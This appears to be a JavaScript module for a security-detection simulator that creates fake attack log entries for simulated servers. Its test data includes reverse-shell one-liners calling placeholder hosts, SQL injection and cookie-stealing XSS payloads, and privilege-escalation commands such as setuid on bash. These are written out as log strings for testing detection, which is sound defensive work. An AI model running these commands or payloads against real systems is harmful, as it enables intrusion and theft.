/**
 * agentRegistry.js
 * ─────────────────────────────────────────────────────────────────────────────
 * Defines the pool of simulated agents (hosts) and provides helpers for
 * generating realistic random attack log objects for each agent.
 *
 * Each agent:
 *   agent_id   - unique identifier  e.g. "agent-web-01"
 *   ip_address - the host's own IP  e.g. "10.0.1.10"
 *   hostname   - human-readable name e.g. "web-server-01"
 *   role       - descriptive role label
 *
 * Attacker IPs are separate — they represent the *source* of the attack.
 * ─────────────────────────────────────────────────────────────────────────────
 */

// ── Agent pool ────────────────────────────────────────────────────────────────

const DEFAULT_AGENTS = [
  { agent_id: 'agent-web-01',    ip_address: '10.0.1.10', hostname: 'web-server-01',    role: 'Web Server'      },
  { agent_id: 'agent-db-01',     ip_address: '10.0.1.20', hostname: 'db-server-01',     role: 'Database Server' },
  { agent_id: 'agent-app-01',    ip_address: '10.0.1.30', hostname: 'app-server-01',    role: 'App Server'      },
  { agent_id: 'agent-bastion-01',ip_address: '10.0.1.40', hostname: 'bastion-host-01',  role: 'Bastion Host'    },
  { agent_id: 'agent-worker-01', ip_address: '10.0.1.50', hostname: 'worker-node-01',   role: 'Worker Node'     },
];

// ── Attacker IP pool (external threat actors) ─────────────────────────────────

const ATTACKER_IPS = [
  '192.168.100.5',
  '203.0.113.42',
  '198.51.100.7',
  '172.16.200.99',
  '45.33.32.156',
  '185.220.101.3',
  '91.108.4.200',
  '104.21.14.88',
];

// ── Helpers ───────────────────────────────────────────────────────────────────

/** Pick a random element from an array */
function pick(arr) {
  return arr[Math.floor(Math.random() * arr.length)];
}

/** Random integer between min and max (inclusive) */
function randInt(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}

/** Random attacker IP */
function attackerIp() {
  return pick(ATTACKER_IPS);
}

// ── Attack log generators ─────────────────────────────────────────────────────
// Each returns a parsedLog object compatible with the detection engine.

const attackGenerators = {

  ssh_brute_force(agent) {
    const ip = attackerIp();
    const users = ['root', 'admin', 'ubuntu', 'ec2-user', 'deploy'];
    const user  = pick(users);
    const port  = randInt(40000, 65000);
    // Return an array — brute force needs multiple hits to trigger the threshold
    return Array.from({ length: randInt(6, 10) }, () => ({
      type: 'ssh_failed',
      ip,
      user,
      raw: `Failed password for ${user} from ${ip} port ${port} ssh2`,
    }));
  },

  suspicious_login(agent) {
    const ip   = attackerIp();
    const user = pick(['root', 'admin', 'administrator']);
    return [{
      type: 'ssh_accepted',
      ip,
      user,
      raw: `Accepted password for ${user} from ${ip} port 22 ssh2`,
    }];
  },

  privilege_escalation(agent) {
    const cmds = ['/bin/bash', 'chmod +s /bin/bash', '/etc/shadow', 'visudo', 'usermod -aG sudo attacker'];
    return [{
      type: 'sudo_command',
      user: 'attacker',
      command: pick(cmds),
      raw: `sudo: attacker : TTY=pts/0 ; COMMAND=${pick(cmds)}`,
    }];
  },

  port_scan(agent) {
    const ip    = attackerIp();
    const start = randInt(20, 1000);
    // 20 sequential port probes — enough to exceed the 15-port threshold
    return Array.from({ length: 20 }, (_, i) => ({
      type: 'port_probe',
      ip,
      port: start + i,
      raw: `Connection attempt from ${ip} to port ${start + i}`,
    }));
  },

  sqli(agent) {
    const ip      = attackerIp();
    const payloads = [
      "GET /search?q=1'+UNION+SELECT+username,password+FROM+users-- HTTP/1.1",
      "GET /user?id=1+OR+1=1-- HTTP/1.1",
      "POST /login?user=admin'-- HTTP/1.1",
    ];
    const request = pick(payloads);
    return [{
      type: 'web_request',
      ip,
      attackType: 'sqli',
      request,
      raw: `${ip} - - [sim] "${request}" 200 512`,
    }];
  },

  xss(agent) {
    const ip      = attackerIp();
    const payloads = [
      'GET /comment?text=<script>document.cookie</script> HTTP/1.1',
      'GET /search?q=<img+src=x+onerror=alert(1)> HTTP/1.1',
    ];
    const request = pick(payloads);
    return [{
      type: 'web_request',
      ip,
      attackType: 'xss',
      request,
      raw: `${ip} - - [sim] "${request}" 200 256`,
    }];
  },

  dos_flood(agent) {
    const ip = attackerIp();
    // 110 identical requests — exceeds the 100-request DoS threshold
    return Array.from({ length: 110 }, () => ({
      type: 'web_request',
      ip,
      raw: `${ip} - - [sim] "GET / HTTP/1.1" 200 1024`,
    }));
  },

  file_integrity(agent) {
    const targets = ['/etc/passwd', '/etc/shadow', '/etc/sudoers', '/root/.ssh/authorized_keys'];
    const path    = pick(targets);
    const actions = ['modified', 'deleted'];
    return [{
      type: 'file_event',
      path,
      action: pick(actions),
      hash: Math.random().toString(16).slice(2, 18),
      raw: `inotify: ${path} ${pick(actions).toUpperCase()}`,
    }];
  },

  reverse_shell(agent) {
    const patterns = [
      'bash -i >& /dev/tcp/192.168.1.200/4444 0>&1',
      'nc -e /bin/bash 10.10.10.10 1337',
      'python3 -c "import socket,subprocess,os;s=socket.socket();s.connect((\'10.0.0.1\',4444))"',
    ];
    return [{
      type: 'reverse_shell',
      raw: pick(patterns),
    }];
  },
};

/** All available attack type keys */
const ATTACK_TYPES = Object.keys(attackGenerators);

/**
 * Generate a random attack log batch for a given agent.
 * @param {object} agent
 * @returns {{ logs: object[], attackType: string }}
 */
function randomAttack(agent) {
  const attackType = pick(ATTACK_TYPES);
  const logs       = attackGenerators[attackType](agent);
  return { logs, attackType };
}

module.exports = { DEFAULT_AGENTS, ATTACK_TYPES, randomAttack, pick, randInt };
